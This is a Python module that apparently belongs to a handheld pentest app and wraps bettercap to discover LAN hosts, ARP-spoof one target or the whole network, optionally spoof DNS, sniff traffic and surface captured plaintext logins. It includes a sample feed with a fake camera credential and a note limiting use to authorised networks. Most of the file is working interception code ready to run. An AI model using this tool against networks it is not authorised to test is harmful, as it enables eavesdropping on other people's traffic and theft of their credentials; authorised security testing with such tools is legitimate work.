#!/usr/bin/env python3
"""UI-free LAN man-in-the-middle driver: wraps bettercap for ARP spoofing + a
live sniff feed. No drawing, no cp0 GUI. main.py (the screens) and cli.py (the
JSON CLI) both import this; neither is imported here.

What it does, in order:
  * discover_hosts()  one-shot bettercap host census (net.probe + net.show),
    returning a ranked list of {ip, mac, vendor, name, gateway}.
  * Session           the live part: starts bettercap against one target (or
    the whole LAN), reads its event stream, and turns it into a tidy summary
    (hosts seen, requests, any credentials bettercap reports) plus the raw
    lines for the escape-hatch view. stop() always sends the matching "off"
    commands before the process goes away, so nothing keeps spoofing.

bettercap is driven non-interactively: a one-shot discovery is
`bettercap -iface <iface> -eval "<cmds>; q"`; the live session is the same
binary left running with stdin open so arp.spoof off / net.sniff off can be
sent before it quits. Tools run straight from PATH; a missing bettercap
returns an empty scan / a clear error rather than crashing.

FAKE / CP0_REAL gate (same pattern as scan.py / wifi_attack.py):
  * On the device (not headless, or CP0_REAL=1) it drives real bettercap.
  * Headless with no CP0_REAL (a computer, cp0-preview, selftest) serves a
    sample household of ~6 devices and a canned sniff feed, so every screen
    renders with no bettercap, no root and no network. Force the sample
    anywhere with CP0_FAKE=1.
Importing or previewing never needs a network, root, or bettercap installed,
and never starts a spoof.

Only point this at your own devices and network, or ones you are authorised
to test. The copy in main.py repeats this; nothing here reaches past the
single target (or the whole LAN) the caller names.
"""
import atexit
import os
import re
import shutil
import struct
import subprocess
import threading
import time

try:
    import cp0
    HEADLESS = bool(cp0.HEADLESS)
except Exception:  # noqa: BLE001
    HEADLESS = os.environ.get("CP0_HEADLESS") == "1"

BETTERCAP = "bettercap"

# Timeouts (seconds) for the one-shot discovery subprocess.
DISCOVER_WAIT = 6          # how long net.probe is left on before net.show
DISCOVER_TIMEOUT = 30


# ---------------------------------------------------------------- fake gate
def _fake():
    if os.environ.get("CP0_FAKE") == "1":
        return True
    if HEADLESS and os.environ.get("CP0_REAL") != "1":
        return True
    return False


FAKE = _fake()


# ---------------------------------------------------------------- sample household
# A sample home LAN so the preview and selftest render end-to-end with no
# bettercap and no network. One device (the Reolink camera) still talks
# plaintext, so the running screen has a credential to show.
FAKE_IFACE = "wlan0"
_FAKE_GATEWAY = {"ip": "192.168.1.1", "mac": "a4:2b:b0:11:22:33",
                  "vendor": "Netgear", "name": "router", "gateway": True}
_FAKE_HOSTS = [
    _FAKE_GATEWAY,
    {"ip": "192.168.1.10", "mac": "b8:27:eb:44:55:66", "vendor": "Raspberry Pi",
     "name": "pi.lan", "gateway": False},
    {"ip": "192.168.1.20", "mac": "00:11:32:aa:bb:cc", "vendor": "Synology",
     "name": "nas.lan", "gateway": False},
    {"ip": "192.168.1.33", "mac": "a4:83:e7:90:12:34", "vendor": "Apple",
     "name": None, "gateway": False},
    {"ip": "192.168.1.42", "mac": "ec:71:db:7f:00:42", "vendor": "Reolink",
     "name": None, "gateway": False},
    {"ip": "192.168.1.66", "mac": "d0:17:c2:ab:cd:ef", "vendor": "Samsung",
     "name": None, "gateway": False},
]

# A believable `bettercap net.show` table for the "v" raw-output view.
_FAKE_NET_SHOW = """\
> net.probe on
> net.show
+----------------+-------------------+---------+--------------+
| IP             | MAC                | Name    | Vendor       |
+----------------+-------------------+---------+--------------+
| 192.168.1.1    | a4:2b:b0:11:22:33  | router  | Netgear      |
| 192.168.1.10   | b8:27:eb:44:55:66  | pi.lan  | Raspberry Pi |
| 192.168.1.20   | 00:11:32:aa:bb:cc  | nas.lan | Synology     |
| 192.168.1.33   | a4:83:e7:90:12:34  |         | Apple        |
| 192.168.1.42   | ec:71:db:7f:00:42  |         | Reolink      |
| 192.168.1.66   | d0:17:c2:ab:cd:ef  |         | Samsung      |
+----------------+-------------------+---------+--------------+
"""

# A canned event feed for the running screen's sample "live" traffic, in the
# same shape real bettercap events arrive in. The camera (192.168.1.42) sends
# a plaintext login so the credential path in the summary has something to show.
_FAKE_FEED = [
    "[14:02:01] [arp.spoof] arp spoofing enabled for 192.168.1.42",
    "[14:02:03] [net.sniff.dns] 192.168.1.42 -> api.reolink.com",
    "[14:02:05] [net.sniff.sni] 192.168.1.42 -> api.reolink.com:443",
    "[14:02:08] [net.sniff.http.request] 192.168.1.42 -> cloud.reolink.com GET /status",
    "[14:02:12] [net.sniff.credential] 192.168.1.42 -> cloud.reolink.com user=admin pass=admin123",
    "[14:02:15] [net.sniff.sni] 192.168.1.42 -> ntp.org:443",
    "[14:02:19] [net.sniff.http.request] 192.168.1.42 -> cloud.reolink.com POST /heartbeat",
]


# ---------------------------------------------------------------- environment
def mode():
    """'sample' when serving the fake household, 'real' when driving bettercap."""
    return "sample" if FAKE else "real"


def have(tool=BETTERCAP):
    """True if `tool` is runnable on this box."""
    return shutil.which(tool) is not None


def _route_table():
    """Parsed /proc/net/route rows as dicts (iface, dest, gateway, flags), all
    as the raw hex strings the kernel writes. A plain read, nothing sent."""
    rows = []
    try:
        with open("/proc/net/route") as f:
            lines = f.read().splitlines()
    except OSError:
        return rows
    for ln in lines[1:]:
        cols = ln.split()
        if len(cols) >= 4:
            rows.append({"iface": cols[0], "dest": cols[1], "gateway": cols[2], "flags": cols[3]})
    return rows


def _hex_to_ip(h):
    try:
        return ".".join(str(b) for b in struct.pack("<I", int(h, 16)))
    except (ValueError, struct.error):
        return None


def default_iface():
    """The interface carrying the default route, or None. FAKE -> FAKE_IFACE."""
    if FAKE:
        return FAKE_IFACE
    for row in _route_table():
        if row["dest"] == "00000000" and int(row["flags"], 16) & 0x2:
            return row["iface"]
    return None


def default_gateway():
    """The default route's gateway IP, or None. FAKE -> the sample router."""
    if FAKE:
        return _FAKE_GATEWAY["ip"]
    for row in _route_table():
        if row["dest"] == "00000000" and int(row["flags"], 16) & 0x2:
            return _hex_to_ip(row["gateway"])
    return None


# ---------------------------------------------------------------- ranking (pure)
def _ip_key(ip):
    try:
        return tuple(int(o) for o in (ip or "").split("."))
    except (ValueError, AttributeError):
        return (999, 999, 999, 999)


def rank_hosts(hosts):
    """Gateway first, then every other host by IP ascending."""
    return sorted(hosts, key=lambda h: (0 if h.get("gateway") else 1, _ip_key(h.get("ip"))))


def label(h):
    """Short display label for a host row: its mDNS name if bettercap saw one,
    else the vendor, else 'unknown'."""
    return h.get("name") or h.get("vendor") or "unknown"


# ---------------------------------------------------------------- parsing (pure)
_IPV4 = r"\d{1,3}(?:\.\d{1,3}){3}"
_MAC = r"[0-9a-fA-F:]{17}"
_ROW_RE = re.compile(r"^\|?\s*(%s)\s*\|\s*(%s)\s*\|\s*([^|]*?)\s*\|\s*([^|]*?)\s*\|?$" % (_IPV4, _MAC))


def parse_net_show(text, gateway_ip=None):
    """bettercap `net.show` table -> [{ip, mac, vendor, name, gateway}]. Only
    the IP | MAC | Name | Vendor data rows count; the header, the +---+ rules
    and the `>` command echoes are skipped. Blank vendor -> 'unknown'; blank
    name -> None. `gateway_ip` flags the matching row."""
    hosts = []
    for raw in text.splitlines():
        m = _ROW_RE.match(raw.strip())
        if not m:
            continue
        ip, mac, name, vendor = m.group(1), m.group(2).lower(), m.group(3).strip(), m.group(4).strip()
        hosts.append({"ip": ip, "mac": mac, "name": name or None,
                      "vendor": vendor or "unknown", "gateway": ip == gateway_ip})
    return hosts


_EVENT_RE = re.compile(r"^\[[^\]]*\]\s*\[([\w.]+)\]\s*(.*)$")
_ARROW_RE = re.compile(r"^(%s)\s*(?:->|→)\s*(.*)$" % _IPV4)
_CRED_WORDS = ("credential", "password", "user=", "login")


def parse_event(line):
    """One bettercap event line -> {tag, host, rest, text, cred} or None for a
    banner / command-echo / blank line. `text` is the one-line human summary
    the running screen's live feed shows; `cred` flags a line worth surfacing
    as a caught credential."""
    m = _EVENT_RE.match(line.strip())
    if not m:
        return None
    tag, rest = m.group(1), m.group(2).strip()
    host = None
    mm = _ARROW_RE.match(rest)
    if mm:
        host, rest = mm.group(1), mm.group(2).strip()
    return {"tag": tag, "host": host, "rest": rest,
            "text": _friendly(tag, host, rest),
            "cred": any(w in (tag + " " + rest).lower() for w in _CRED_WORDS)}


def _friendly(tag, host, rest):
    who = host or "a device"
    if tag.endswith("credential"):
        return "%s sent a login: %s" % (who, rest)
    if tag.endswith("sni") or "https" in tag:
        return "%s connected to %s (https)" % (who, rest.split(":")[0] or rest)
    if tag.endswith("http.request"):
        return "%s visited %s" % (who, rest.split(" ")[0] if rest else "a site")
    if tag.endswith("dns"):
        return "%s looked up %s" % (who, rest)
    if tag.startswith("arp.spoof"):
        return rest or tag
    return "%s: %s" % (who, rest) if rest else tag


# ---------------------------------------------------------------- tool runner
def _run(argv, timeout):
    """Run a tool once, capture text. Returns (rc, stdout); never raises.
    rc 127 = tool missing, 124 = timed out."""
    try:
        r = subprocess.run(argv, capture_output=True, text=True, timeout=timeout)
        return r.returncode, r.stdout
    except FileNotFoundError:
        return 127, ""
    except subprocess.TimeoutExpired:
        return 124, ""
    except Exception as e:  # noqa: BLE001
        return 1, str(e)[:120]


def _log(raw, argv, out):
    if raw is not None:
        raw.append("$ " + " ".join(argv))
        if out.strip():
            raw.append(out.strip())


# ---------------------------------------------------------------- discovery
def discover_hosts(iface, progress=None, raw=None):
    """A host census via bettercap: `net.probe on`, a short wait, `net.show`.
    Returns a ranked list of {ip, mac, vendor, name, gateway}. FAKE -> the
    sample household. [] if bettercap is missing or nothing answers."""
    if FAKE:
        if raw is not None:
            raw.append("$ bettercap -iface %s -eval 'net.probe on; sleep %d; net.show; q'"
                       % (iface, DISCOVER_WAIT))
            raw.append(_FAKE_NET_SHOW)
        hosts = [dict(h) for h in _FAKE_HOSTS]
        if progress:
            for i, h in enumerate(hosts):
                time.sleep(0.1)
                progress(i + 1, len(hosts), h["ip"])
        return rank_hosts(hosts)
    if not have(BETTERCAP):
        return []
    gw = default_gateway()
    exprs = "net.probe on; sleep %d; net.probe off; net.show; q" % DISCOVER_WAIT
    argv = ["sudo", "-n", BETTERCAP, "-iface", iface, "-no-colors", "-eval", exprs]
    rc, out = _run(argv, DISCOVER_TIMEOUT)
    _log(raw, argv, out)
    hosts = parse_net_show(out, gateway_ip=gw)
    if progress:
        progress(len(hosts), len(hosts), None)
    return rank_hosts(hosts)


# ---------------------------------------------------------------- live session
class Session:
    """One live run against a single target IP (or the whole LAN when `target`
    is None): ARP-spoof it through this box via bettercap, sniff its traffic,
    and keep a tidy running summary. stop() is the only thing that may leave
    anything behind if it is skipped, so callers must always call it, even on
    a crash or an app quit (main.py registers it with atexit).

    FAKE replays `_FAKE_FEED` on a timer instead of touching a process, so the
    running screen renders the same way with no bettercap and no network."""

    def __init__(self, iface, target, dns=False, raw=None):
        self.iface = iface
        self.target = target           # an IP string, or None = whole network
        self.dns = dns
        self.raw = raw if raw is not None else []
        self.events = []               # most recent parsed events, newest last
        self.hosts_seen = set()
        self.requests = 0
        self.creds = []                 # human-readable lines, newest last
        self.started_at = None
        self.error = None
        self._proc = None
        self._thread = None
        self._lock = threading.Lock()
        self._running = False
        self._fake_i = 0
        self._fake_next = 0.0

    def _exprs(self):
        out = []
        if self.target:
            out.append("set arp.spoof.targets %s" % self.target)
        out += ["arp.spoof on", "net.sniff on"]
        if self.dns:
            out += ["set dns.spoof.all true", "dns.spoof on"]
        return out

    def start(self):
        self.started_at = time.time()
        self._running = True
        if FAKE:
            self._fake_next = time.time() + 0.8
            return
        argv = ["sudo", "-n", BETTERCAP, "-iface", self.iface, "-no-colors",
                "-eval", "; ".join(self._exprs())]
        try:
            self._proc = subprocess.Popen(argv, stdin=subprocess.PIPE, stdout=subprocess.PIPE,
                                          stderr=subprocess.STDOUT, text=True, bufsize=1)
        except OSError as e:
            self.error = "%s: %s" % (type(e).__name__, e)
            self._running = False
            return
        self._thread = threading.Thread(target=self._reader, daemon=True)
        self._thread.start()

    def _reader(self):
        try:
            for line in self._proc.stdout:
                line = line.rstrip("\n")
                ev = parse_event(line)
                with self._lock:
                    self.raw.append(line)
                    if ev:
                        self._apply(ev)
        except (OSError, ValueError):
            pass

    def _apply(self, ev):
        self.events.append(ev)
        del self.events[:-40]
        if ev.get("host"):
            self.hosts_seen.add(ev["host"])
        if ev["tag"].endswith("http.request"):
            self.requests += 1
        if ev.get("cred"):
            self.creds.append(ev["text"])

    def poll(self):
        """Advance the FAKE feed on a timer (call once per frame); a no-op for
        a real session, whose reader thread updates state as lines arrive."""
        if FAKE and self._running:
            now = time.time()
            while self._fake_i < len(_FAKE_FEED) and now >= self._fake_next:
                line = _FAKE_FEED[self._fake_i]
                ev = parse_event(line)
                self.raw.append(line)
                if ev:
                    self._apply(ev)
                self._fake_i += 1
                self._fake_next = now + 0.7

    def summary(self):
        with self._lock:
            return {"hosts": len(self.hosts_seen), "requests": self.requests,
                    "creds": list(self.creds), "events": list(self.events[-6:])}

    def stop(self):
        """Turn the spoof (and dns.spoof, if it was on) off, then let bettercap
        quit. Safe to call more than once; always leaves nothing running."""
        if not self._running:
            return
        self._running = False
        if FAKE:
            return
        proc, self._proc = self._proc, None
        if proc and proc.poll() is None:
            try:
                proc.stdin.write("arp.spoof off; dns.spoof off; quit\n")
                proc.stdin.flush()
            except (OSError, ValueError):
                pass
            try:
                proc.wait(timeout=5)
            except subprocess.TimeoutExpired:
                proc.terminate()
                try:
                    proc.wait(timeout=3)
                except subprocess.TimeoutExpired:
                    proc.kill()


# Belt-and-braces: if a Session is ever left without stop() being called
# (a crash, a hard kill), this best-effort pass runs at interpreter exit.
_live_sessions = []


def track(session):
    """Register a Session so process exit stops it even if the caller didn't."""
    _live_sessions.append(session)
    return session


@atexit.register
def _stop_all():
    for s in _live_sessions:
        try:
            s.stop()
        except Exception:  # noqa: BLE001
            pass


# ---------------------------------------------------------------- screen-flow model
# The app's screen flow as a pure, headless-testable model so the GUI (main.py)
# and the selftest share one source of truth for the transitions.
_FLOW = {
    ("idle", "scan"): "scanning",
    ("scanning", "done"): "results",
    ("scanning", "back"): "idle",
    ("results", "pick"): "confirm",
    ("results", "scan"): "scanning",
    ("results", "back"): "idle",
    ("confirm", "start"): "running",
    ("confirm", "cancel"): "results",
    ("running", "stop"): "results",
}


def next_screen(screen, event):
    """Next screen for (screen, event); unchanged screen for an unknown pair."""
    return _FLOW.get((screen, event), screen)
